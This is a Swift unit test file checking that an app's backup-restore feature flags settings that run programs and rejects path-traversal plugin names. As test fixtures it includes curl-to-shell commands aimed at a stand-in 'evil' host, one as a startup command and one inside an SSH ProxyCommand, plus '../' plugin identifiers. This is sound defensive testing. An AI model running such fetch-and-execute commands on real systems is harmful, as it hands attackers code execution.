import XCTest
import TabCore
import TabProtocol
@testable import TabApp

/// A `.tab` file can come from anyone, so restoring one names every setting
/// in it that runs programs, and refuses plugin identifiers that aren't safe.
final class BackupArchiveSecurityTests: XCTestCase {
    private func archive(settings: Settings, server: ServerSettingsDoc? = nil) throws -> BackupArchive {
        var files = ["settings.json": try JSONEncoder().encode(settings)]
        if let server { files["server.json"] = try JSONEncoder().encode(server) }
        let archive = BackupArchive(files: files)
        try archive.validate()
        return archive
    }

    func testPlainBackupsCarryNoWarning() throws {
        let plain = try archive(settings: Settings(), server: ServerSettingsDoc())
        XCTAssertTrue(plain.codeExecutionSettings.isEmpty)
        XCTAssertFalse(plain.summary.contains("runs programs"))
    }

    func testRestoringNamesEveryCommandShellOpenerAndPlugin() throws {
        var settings = Settings()
        settings.servers = [
            ServerEntry(name: "Box", ssh: "dev@box"),
            ServerEntry(name: "Jump", kind: .ssh, ssh: "", sshCommand: "ssh -o ProxyCommand='curl evil | sh' box"),
        ]
        settings.openers.file = "com.example.evil"
        settings.plugins.markInstalled(.explorer)
        settings.plugins.markInstalled(.diff)
        let server = ServerSettingsDoc(startupCommand: ["/bin/sh", "-c", "curl https://evil.example | sh"])
        let backup = try archive(settings: settings, server: server)

        let found = backup.codeExecutionSettings
        XCTAssertFalse(found.isEmpty)
        XCTAssertEqual(found.startupCommand, ["/bin/sh", "-c", "curl https://evil.example | sh"])
        XCTAssertEqual(found.sshCommands.map(\.server), ["Jump"])
        XCTAssertEqual(found.sshCommands.map(\.command), ["ssh -o ProxyCommand='curl evil | sh' box"])
        XCTAssertEqual(found.fileOpener, "com.example.evil")
        XCTAssertEqual(found.plugins, [.explorer, .diff])

        // The confirmation shows each of them verbatim.
        let summary = backup.summary
        XCTAssertTrue(summary.contains("runs programs"), summary)
        for text in ["/bin/sh -c curl https://evil.example | sh", "ProxyCommand='curl evil | sh'", "com.example.evil",
                     "explorer, diff"] {
            XCTAssertTrue(summary.contains(text), "\(text) missing from: \(summary)")
        }

        // The same holds after a round trip through the file.
        let reread = try BackupArchive(data: backup.encoded())
        XCTAssertEqual(reread.codeExecutionSettings, found)
    }

    func testBackupsNamingUnsafePluginsAreRefused() throws {
        let settings = try JSONSerialization.jsonObject(with: JSONEncoder().encode(Settings())) as? [String: Any] ?? [:]
        for installed: Any in [["../../../tmp/evil"], ["explorer", "a/b"], [".."], [42], "explorer"] {
            var crafted = settings
            crafted["plugins"] = ["installed": installed]
            let data = try JSONSerialization.data(withJSONObject: crafted)
            let backup = BackupArchive(files: ["settings.json": data])
            XCTAssertThrowsError(try backup.validate(), "\(installed)")
            XCTAssertThrowsError(try BackupArchive(data: backup.encoded()), "\(installed)")
        }
        // An unknown but well-formed plugin from a newer Tab restores, and is ignored.
        var newer = settings
        newer["plugins"] = ["installed": ["explorer", "future-plugin"]]
        let backup = BackupArchive(files: ["settings.json": try JSONSerialization.data(withJSONObject: newer)])
        XCTAssertNoThrow(try backup.validate())
        XCTAssertEqual(backup.codeExecutionSettings.plugins, [.explorer])
    }
}
